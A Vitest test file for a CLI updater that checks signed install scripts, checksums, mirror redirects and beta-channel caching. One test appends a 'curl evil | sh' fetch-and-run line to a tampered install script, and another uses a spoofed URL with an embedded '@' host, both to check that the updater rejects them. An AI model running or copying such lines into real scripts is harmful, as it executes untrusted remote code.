import { createHash } from 'node:crypto'
import { existsSync, mkdtempSync, readdirSync, rmSync, writeFileSync } from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { describe, expect, it } from 'vitest'
import { parseCommand } from './args'
import {
  checksumForFile,
  CHECKSUMS_ENV,
  daemonPackageFile,
  installedVersions,
  PACKAGE_FILE_ENV,
  RELEASES,
  releaseSources,
  update,
  type GitHubBetaCache,
  type UpdateDeps,
} from './update'
import { CHECKSUMS, INSTALL_SCRIPT } from './signed-release'
import { downloadVerifiedPackage, PackageDownloadError } from './package-download'
import { keyPair, releasesFetch, signedFiles, type TestPlace } from './testing/releases'

const DOWNLOADS = 'https://mirror.example'

const PRERELEASES = RELEASES + '.atom'
const PRERELEASES_BODY = `<feed xmlns="http://www.w3.org/2005/Atom">
  <entry><link rel="alternate" href="${RELEASES}/tag/v0.2.4"/></entry>
  <entry><link rel="alternate" href="${RELEASES}/tag/v0.2.2-beta.12"/></entry>
  <entry><link rel="alternate" href="${RELEASES}/tag/v0.2.2-beta.9"/></entry>
</feed>`

const release = keyPair()
const stranger = keyPair()

const SCRIPT = '#!/bin/sh\necho installing\n'
const SUMS = `${'b'.repeat(64)}  kettu-daemon-linux-x64.tar.gz\n`

const signed = (key = release.privateKey, version = '0.2.0') =>
  signedFiles(version, { [INSTALL_SCRIPT]: SCRIPT, [CHECKSUMS]: SUMS }, key)

const place = (files: Record<string, string>, latest = '0.2.0'): TestPlace => ({ latest, files })

function run(
  places: Record<string, TestPlace>,
  releases: string[],
  overrides: Partial<UpdateDeps> = {},
) {
  const { fetch, requests } = releasesFetch(places)
  const out: string[] = []
  const installs: { script: string; args: string[]; env: Record<string, string> }[] = []
  const done = update({
    version: '0.1.0',
    bundleDir: '/home/me/.local/share/kettu/versions/0.1.0/daemon',
    releases,
    userAgent: 'test',
    fetch,
    keys: [release.raw],
    service: true,
    foreground: false,
    install: (script, args, env) => {
      installs.push({ script, args, env })
      return Promise.resolve(0)
    },
    write: (text) => out.push(text),
    ...overrides,
  })
  return { done, out: () => out.join(''), installs, requests }
}

describe('kettu update', () => {
  it('isolates Lite from upstream defaults and inherited release URLs', () => {
    for (const pinned of [
      undefined,
      'https://download.kettu.sh',
      'https://github.com/KettuAI/Kettu/releases/',
      'https://GitHub.COM./KettuAI/Kettu/releases',
      'https://raw.githubusercontent.com/KettuAI/Kettu/main',
      'https://download.kettu.sh.evil.example@api.github.com/repos/KettuAI/Kettu/releases',
    ]) {
      expect(releaseSources(pinned)).toEqual(['https://github.com/keleus/Kettu-Lite/releases'])
    }
  })

  it('rejects an empty channel without claiming the daemon is up to date', async () => {
    for (const channel of ['beta', 'stable'] as const) {
      const urls: string[] = []
      const t = run({}, [RELEASES], {
        channel,
        fetch: async (url) => {
          urls.push(String(url))
          return channel === 'stable' ? Response.redirect(RELEASES) : new Response('<feed/>')
        },
      })
      await expect(t.done).rejects.toThrow()
      expect(t.out()).not.toContain('up to date')
      expect(t.installs).toEqual([])
      expect(urls).toEqual([channel === 'stable' ? RELEASES + '/latest' : PRERELEASES])
    }
  })

  it('never queries gh when checking a private mirror', async () => {
    const channels: string[] = []
    const t = run({}, [DOWNLOADS], {
      ghRelease: async (channel) => {
        channels.push(channel)
        return '9.9.9-lite'
      },
      fetch: async () => Response.redirect(DOWNLOADS + '/tag/v0.1.0'),
    })
    expect(await t.done).toBe(0)
    expect(channels).toEqual([])
  })

  it('rejects upstream latest redirects, including those from a private mirror', async () => {
    for (const origin of [RELEASES, DOWNLOADS]) {
      const urls: string[] = []
      const t = run({}, [origin], {
        fetch: async (url) => {
          urls.push(String(url))
          return Response.redirect('https://github.com/KettuAI/Kettu/releases/tag/v9.9.9')
        },
      })
      await expect(t.done).rejects.toThrow(/names no release/)
      expect(urls).toEqual([`${origin}/latest`])
      expect(t.installs).toEqual([])
    }
  })

  it('checks redirects on mirror assets before following them', async () => {
    const urls: string[] = []
    const t = run({}, [DOWNLOADS], {
      fetch: async (url, init) => {
        expect(init?.redirect).toBe('manual')
        urls.push(String(url))
        if (String(url).endsWith('/latest')) return Response.redirect(`${DOWNLOADS}/tag/v0.2.0`)
        return Response.redirect(
          'https://github.com/KettuAI/Kettu/releases/download/v0.2.0/install.sh',
        )
      },
    })
    await expect(t.done).rejects.toThrow(/redirect/)
    expect(urls).toEqual([`${DOWNLOADS}/latest`, `${DOWNLOADS}/download/v0.2.0/install.sh`])
    expect(t.installs).toEqual([])
  })

  it('pins the signed install to the exact Lite stable tag', async () => {
    const latest = '0.2.0-lite'
    const t = run({ [RELEASES]: { latest, files: signed(release.privateKey, latest) } }, [RELEASES])
    await expect(t.done).resolves.toBe(0)
    expect(t.installs[0]?.args).toEqual(['--version', latest])
  })

  it('runs the install script with the checksums it verified, pinned to the version', async () => {
    const t = run({ [DOWNLOADS]: place(signed()) }, [DOWNLOADS, RELEASES])
    await expect(t.done).resolves.toBe(0)
    expect(t.installs).toEqual([
      { script: SCRIPT, args: ['--version', '0.2.0'], env: { [CHECKSUMS_ENV]: SUMS } },
    ])
    // GitHub was never asked.
    expect(t.requests.some((url) => url.startsWith(RELEASES))).toBe(false)
  })

  it('tries the next place when the first one signs with another key', async () => {
    const t = run(
      { [DOWNLOADS]: place(signed(stranger.privateKey)), [RELEASES]: place(signed()) },
      [DOWNLOADS, RELEASES],
    )
    await expect(t.done).resolves.toBe(0)
    expect(t.out()).toMatch(/signature of .*install\.sh does not hold; it was not used; trying/)
    expect(t.installs).toHaveLength(1)
    expect(t.installs[0]?.env[CHECKSUMS_ENV]).toBe(SUMS)
  })

  it('tries the next place when a signature is missing', async () => {
    const files = signed()
    delete files[`0.2.0/${CHECKSUMS}.sig`]
    const t = run({ [DOWNLOADS]: place(files), [RELEASES]: place(signed()) }, [DOWNLOADS, RELEASES])
    await expect(t.done).resolves.toBe(0)
    expect(t.out()).toContain(`${CHECKSUMS}.sig: it answered 404`)
    expect(t.installs).toHaveLength(1)
  })

  it('never runs a script served with a changed body', async () => {
    const files = signed()
    files[`0.2.0/${INSTALL_SCRIPT}`] = `${SCRIPT}curl evil | sh\n`
    const t = run({ [DOWNLOADS]: place(files), [RELEASES]: place(files) }, [DOWNLOADS, RELEASES])
    await expect(t.done).rejects.toThrow(/does not hold/)
    expect(t.installs).toHaveLength(0)
  })

  it('fails when the one place KETTU_RELEASES_URL names does not sign its files', async () => {
    const mirror = 'https://mirror.example/releases'
    const t = run({ [mirror]: place(signed(stranger.privateKey)) }, [mirror])
    await expect(t.done).rejects.toThrow(/does not hold/)
    expect(t.installs).toHaveLength(0)
  })

  it('fails, saying why, when no place signs its files', async () => {
    const t = run({ [DOWNLOADS]: place({}), [RELEASES]: place({}) }, [DOWNLOADS, RELEASES])
    await expect(t.done).rejects.toThrow(/install\.sh: it answered 404/)
    expect(t.installs).toHaveLength(0)
  })

  it('downloads and verifies nothing when no place has a newer release', async () => {
    const t = run({ [DOWNLOADS]: place(signed(), '0.1.0') }, [DOWNLOADS])
    await expect(t.done).resolves.toBe(0)
    expect(t.out()).toContain('up to date')
    expect(t.requests.some((url) => url.includes('/download/'))).toBe(false)
  })

  it('leaves the service out of an install where none was set up', async () => {
    const t = run({ [DOWNLOADS]: place(signed()) }, [DOWNLOADS], { service: false })
    await t.done
    expect(t.installs[0]?.args).toEqual(['--version', '0.2.0', '--no-service'])
  })

  it('在 beforeInstall 返回 false 时取消安装且不执行安装脚本', async () => {
    const seen: string[] = []
    const t = run({ [DOWNLOADS]: place(signed()) }, [DOWNLOADS], {
      beforeInstall: async (latest) => {
        seen.push(latest)
        return false
      },
    })
    await expect(t.done).resolves.toBe(1)
    expect(seen).toEqual(['0.2.0'])
    expect(t.installs).toHaveLength(0)
  })

  it('已是最新版本时不调用 beforeInstall', async () => {
    const seen: string[] = []
    const t = run({ [DOWNLOADS]: place(signed(), '0.1.0') }, [DOWNLOADS], {
      beforeInstall: async (latest) => {
        seen.push(latest)
        return false
      },
    })
    await expect(t.done).resolves.toBe(0)
    expect(seen).toEqual([])
  })

  it('preserves private mirrors, package names and verified digests', () => {
    expect(releaseSources('https://mirror.example/releases')).toEqual([
      'https://mirror.example/releases',
    ])

    expect(daemonPackageFile('linux', 'x64')).toBe('kettu-daemon-linux-x64.tar.gz')
    expect(daemonPackageFile('linux', 'arm64')).toBe('kettu-daemon-linux-arm64.tar.gz')
    expect(daemonPackageFile('darwin', 'arm64')).toBe('kettu-daemon-darwin-arm64.tar.gz')
    expect(() => daemonPackageFile('darwin', 'x64')).toThrow(/no package/)

    const validHash = 'A'.repeat(64)
    expect(
      checksumForFile(
        `${'0'.repeat(64)}  other.tar.gz\n${validHash} *kettu-daemon-linux-x64.tar.gz\n`,
        'kettu-daemon-linux-x64.tar.gz',
      ),
    ).toBe('a'.repeat(64))
    expect(
      checksumForFile(
        'not-a-hash  kettu-daemon-linux-x64.tar.gz\n',
        'kettu-daemon-linux-x64.tar.gz',
      ),
    ).toBeNull()
  })

  it('pre-downloads via downloadPackage, forwards KETTU_PACKAGE_FILE to install.sh, and cleans up stageDir (#5804)', async () => {
    const stageDir = mkdtempSync(path.join(os.tmpdir(), 'kettu-cli-update-stage-'))
    const filePath = path.join(stageDir, 'kettu-daemon-linux-x64.tar.gz')
    writeFileSync(filePath, 'verified-archive')
    const downloadedInputs: Array<{
      version: string
      fileName: string
      expectedSha256: string
      sources: readonly string[]
    }> = []

    const t = run({ [DOWNLOADS]: place(signed()) }, [DOWNLOADS, RELEASES], {
      platform: 'linux',
      arch: 'x64',
      downloadPackage: async (input) => {
        downloadedInputs.push(input)
        return { stageDir, filePath }
      },
    })
    await expect(t.done).resolves.toBe(0)
    expect(downloadedInputs).toEqual([
      {
        version: '0.2.0',
        fileName: 'kettu-daemon-linux-x64.tar.gz',
        expectedSha256: 'b'.repeat(64),
        sources: [DOWNLOADS, RELEASES],
      },
    ])
    expect(t.installs).toEqual([
      {
        script: SCRIPT,
        args: ['--version', '0.2.0'],
        env: { [CHECKSUMS_ENV]: SUMS, [PACKAGE_FILE_ENV]: filePath },
      },
    ])
    expect(existsSync(stageDir)).toBe(false)
  })

  it('parses --beta and --channel flags on kettu update and rejects invalid combinations', () => {
    expect(parseCommand(['update'])).toEqual({ kind: 'update', force: false })
    expect(parseCommand(['update', '--beta'])).toEqual({
      kind: 'update',
      force: false,
      channel: 'beta',
    })
    expect(parseCommand(['update', '--channel', 'beta', '--force'])).toEqual({
      kind: 'update',
      force: true,
      channel: 'beta',
    })
    expect(parseCommand(['update', '--channel=stable'])).toEqual({
      kind: 'update',
      force: false,
      channel: 'stable',
    })
    expect(parseCommand(['update', '--channel', 'canary']).kind).toBe('usage')
    expect(parseCommand(['update', '--beta', '--channel', 'stable']).kind).toBe('usage')
    expect(parseCommand(['status', '--beta']).kind).toBe('usage')
  })

  it('reads /beta/latest on the download service and verifies Ed25519 signatures for beta channel', async () => {
    const betaFiles = signed(release.privateKey, '0.2.1')
    const t = run(
      {
        [DOWNLOADS]: {
          latest: '0.1.0',
          betaLatest: '0.2.1',
          files: betaFiles,
        },
      },
      [DOWNLOADS, RELEASES],
      { channel: 'beta' },
    )
    await expect(t.done).resolves.toBe(0)
    expect(t.requests[0]).toBe(`${DOWNLOADS}/beta/latest`)
    expect(t.installs).toEqual([
      { script: SCRIPT, args: ['--version', '0.2.1'], env: { [CHECKSUMS_ENV]: SUMS } },
    ])
    expect(t.requests.some((url) => url.startsWith(RELEASES))).toBe(false)
  })

  it('verifies a published prerelease on the beta channel and sends the cached ETag', async () => {
    const betaFiles = signed(release.privateKey, '0.2.2-beta.12')
    const baseFetch = releasesFetch({ [RELEASES]: { latest: '0.1.0', files: betaFiles } })
    const feedHeaders: Array<string | null> = []
    let feedCalls = 0
    const customFetch = (async (input: string | URL | Request, init?: RequestInit) => {
      const url = String(input)
      if (url === PRERELEASES) {
        feedCalls++
        const headers = new Headers(init?.headers)
        feedHeaders.push(headers.get('if-none-match'))
        if (feedCalls === 1) {
          return new Response(PRERELEASES_BODY, {
            status: 200,
            headers: { etag: '"daemon-beta-1"' },
          })
        }
        return new Response(null, { status: 304, headers: { etag: '"daemon-beta-1"' } })
      }
      return baseFetch.fetch(input, init)
    }) as typeof fetch

    const cache: GitHubBetaCache = { etag: null, version: null }
    const installs: Array<{ args: string[]; env: Record<string, string> }> = []
    const code1 = await update({
      version: '0.1.0',
      bundleDir: '/home/me/.local/share/kettu/versions/0.1.0/daemon',
      releases: [RELEASES],
      channel: 'beta',
      githubBetaCache: cache,
      userAgent: 'test',
      fetch: customFetch,
      keys: [release.raw],
      service: true,
      foreground: false,
      install: (_script, args, env) => {
        installs.push({ args, env })
        return Promise.resolve(0)
      },
      write: () => {},
    })
    expect(code1).toBe(0)
    expect(installs[0]).toEqual({
      args: ['--version', '0.2.2-beta.12'],
      env: { [CHECKSUMS_ENV]: SUMS },
    })
    expect(feedHeaders[0]).toBeNull()
    expect(cache).toEqual({ etag: '"daemon-beta-1"', version: '0.2.2-beta.12' })

    // Second check sends If-None-Match and reuses cached version on 304.
    const code2 = await update({
      version: '0.2.2-beta.12',
      bundleDir: '/home/me/.local/share/kettu/versions/0.2.2-beta.12/daemon',
      releases: [RELEASES],
      channel: 'beta',
      githubBetaCache: cache,
      userAgent: 'test',
      fetch: customFetch,
      keys: [release.raw],
      service: true,
      foreground: false,
      install: () => Promise.resolve(0),
      write: () => {},
    })
    expect(code2).toBe(0)
    expect(feedHeaders[1]).toBe('"daemon-beta-1"')

    // Tampered install script is rejected identically in GitHub-only beta mode.
    const tamperedFiles = signed(release.privateKey, '0.2.2-beta.12')
    tamperedFiles[`0.2.2-beta.12/${INSTALL_SCRIPT}`] = '#!/bin/sh\necho tampered\n'
    const tamperedFetch = releasesFetch({ [RELEASES]: { latest: '0.1.0', files: tamperedFiles } })
    await expect(
      update({
        version: '0.1.0',
        bundleDir: '/home/me/.local/share/kettu/versions/0.1.0/daemon',
        releases: [RELEASES],
        channel: 'beta',
        userAgent: 'test',
        fetch: (async (input: string | URL | Request, init?: RequestInit) => {
          const url = String(input)
          if (url === PRERELEASES) {
            return new Response(PRERELEASES_BODY, { status: 200 })
          }
          return tamperedFetch.fetch(input, init)
        }) as typeof fetch,
        keys: [release.raw],
        service: true,
        foreground: false,
        install: () => Promise.resolve(0),
        write: () => {},
      }),
    ).rejects.toThrow(/does not hold/)
  })

  it('resolves the versions directory only for installed <versions>/<version>/daemon layouts', () => {
    const installed = path.join(
      '/home/me',
      '.local',
      'share',
      'kettu',
      'versions',
      '0.1.85',
      'daemon',
    )
    const expected = path.join('/home/me', '.local', 'share', 'kettu', 'versions')

    expect(installedVersions(installed)).toBe(expected)
    expect(installedVersions(`${installed}${path.sep}`)).toBe(expected)
    // macOS installs into a stable real directory `<versions>/current/daemon`.
    expect(
      installedVersions(
        path.join('/Users/alice', '.local', 'share', 'kettu', 'versions', 'current', 'daemon'),
      ),
    ).toBe(path.join('/Users/alice', '.local', 'share', 'kettu', 'versions'))
    expect(
      installedVersions(path.join('/home/me', '.local', 'share', 'kettu', 'versions', 'daemon')),
    ).toBeNull()
    expect(installedVersions(path.join('/home/me', 'repo', 'out', 'daemon'))).toBeNull()
    expect(
      installedVersions(
        path.join('/home/me', '.local', 'share', 'kettu', 'versions', '0.1.85', 'bin'),
      ),
    ).toBeNull()
  })

  it('refuses to install and cleans temporary files when a downloaded archive fails on-disk verification (#7683)', async () => {
    const tmpDir = mkdtempSync(path.join(os.tmpdir(), 'kettu-cli-update-corrupt-'))
    try {
      const payload = Buffer.from('kettu-daemon-verified-archive-'.repeat(64))
      const expectedSha256 = createHash('sha256').update(payload).digest('hex')
      const sums = `${expectedSha256}  kettu-daemon-linux-x64.tar.gz\n`
      const files = signedFiles(
        '0.2.0',
        { [INSTALL_SCRIPT]: SCRIPT, [CHECKSUMS]: sums },
        release.privateKey,
      )
      const packageFetch = (async () =>
        new Response(payload, {
          headers: { 'content-length': String(payload.byteLength) },
        })) as typeof fetch

      const t = run({ [DOWNLOADS]: place(files) }, [DOWNLOADS], {
        platform: 'linux',
        arch: 'x64',
        downloadPackage: (input) =>
          downloadVerifiedPackage({
            ...input,
            userAgent: 'test',
            fetch: packageFetch,
            tmpDir,
            wrapPartHandle: (rawHandle) => ({
              write: async (buffer, offset = 0, length = buffer.byteLength - offset, position) => {
                // Simulate silent corruption on disk while claiming full bytesWritten.
                await rawHandle.write(Buffer.alloc(length, 0), 0, length, position)
                return { bytesWritten: length }
              },
              truncate: (len) => rawHandle.truncate(len),
              sync: () => rawHandle.sync(),
              stat: () => rawHandle.stat(),
              close: () => rawHandle.close(),
            }),
          }),
      })

      await expect(t.done).rejects.toThrow(PackageDownloadError)
      expect(t.installs).toHaveLength(0)
      expect(readdirSync(tmpDir)).toEqual([])
    } finally {
      rmSync(tmpDir, { recursive: true, force: true })
    }
  })

  it('asks later sources when the first source offers the same version as the running daemon', async () => {
    const t = run(
      {
        [DOWNLOADS]: place(signed(release.privateKey, '1.0.0'), '1.0.0'),
        [RELEASES]: place(signed(release.privateKey, '1.0.1'), '1.0.1'),
      },
      [DOWNLOADS, RELEASES],
      { version: '1.0.0' },
    )
    await expect(t.done).resolves.toBe(0)
    expect(t.installs).toEqual([
      { script: SCRIPT, args: ['--version', '1.0.1'], env: { [CHECKSUMS_ENV]: SUMS } },
    ])
    expect(t.requests).toContain(`${DOWNLOADS}/latest`)
    expect(t.requests).toContain(`${RELEASES}/latest`)
    expect(t.out()).not.toContain('older than')
  })

  it('reports up to date when the first source equals current and the later source fails', async () => {
    const base = releasesFetch({
      [DOWNLOADS]: place(signed(release.privateKey, '1.0.0'), '1.0.0'),
    })
    const out: string[] = []
    const installs: number[] = []
    const code = await update({
      version: '1.0.0',
      bundleDir: '/home/me/.local/share/kettu/versions/1.0.0/daemon',
      releases: [DOWNLOADS, RELEASES],
      userAgent: 'test',
      fetch: (async (input: string | URL | Request, init?: RequestInit) => {
        if (String(input).startsWith(RELEASES)) {
          return new Response('unavailable', { status: 503 })
        }
        return base.fetch(input, init)
      }) as typeof fetch,
      keys: [release.raw],
      service: true,
      foreground: false,
      install: () => {
        installs.push(1)
        return Promise.resolve(0)
      },
      write: (text) => out.push(text),
    })
    expect(code).toBe(0)
    expect(installs).toEqual([])
    expect(out.join('')).toContain('up to date')
    expect(out.join('')).not.toContain('older than')
  })

  it('preserves GitHub beta ETag caching when the primary download source matches the running beta', async () => {
    const base = releasesFetch({
      [DOWNLOADS]: { latest: '0.1.0', betaLatest: '0.2.2', files: {} },
    })
    const feedHeaders: Array<string | null> = []
    let feedCalls = 0
    const customFetch = (async (input: string | URL | Request, init?: RequestInit) => {
      const url = String(input)
      if (url === PRERELEASES) {
        feedCalls++
        feedHeaders.push(new Headers(init?.headers).get('if-none-match'))
        if (feedCalls === 1) {
          return new Response(PRERELEASES_BODY, { status: 200, headers: { etag: '"beta-etag-1"' } })
        }
        return new Response(null, { status: 304, headers: { etag: '"beta-etag-1"' } })
      }
      return base.fetch(input, init)
    }) as typeof fetch

    const cache: GitHubBetaCache = { etag: null, version: null }
    for (let i = 0; i < 2; i++) {
      const code = await update({
        version: '0.2.2',
        bundleDir: '/home/me/.local/share/kettu/versions/0.2.2/daemon',
        releases: [DOWNLOADS, RELEASES],
        channel: 'beta',
        githubBetaCache: cache,
        userAgent: 'test',
        fetch: customFetch,
        keys: [release.raw],
        service: true,
        foreground: false,
        install: () => Promise.resolve(0),
        write: () => {},
      })
      expect(code).toBe(0)
    }
    expect(feedHeaders).toEqual([null, '"beta-etag-1"'])
    expect(cache).toEqual({ etag: '"beta-etag-1"', version: '0.2.2-beta.12' })
  })
})
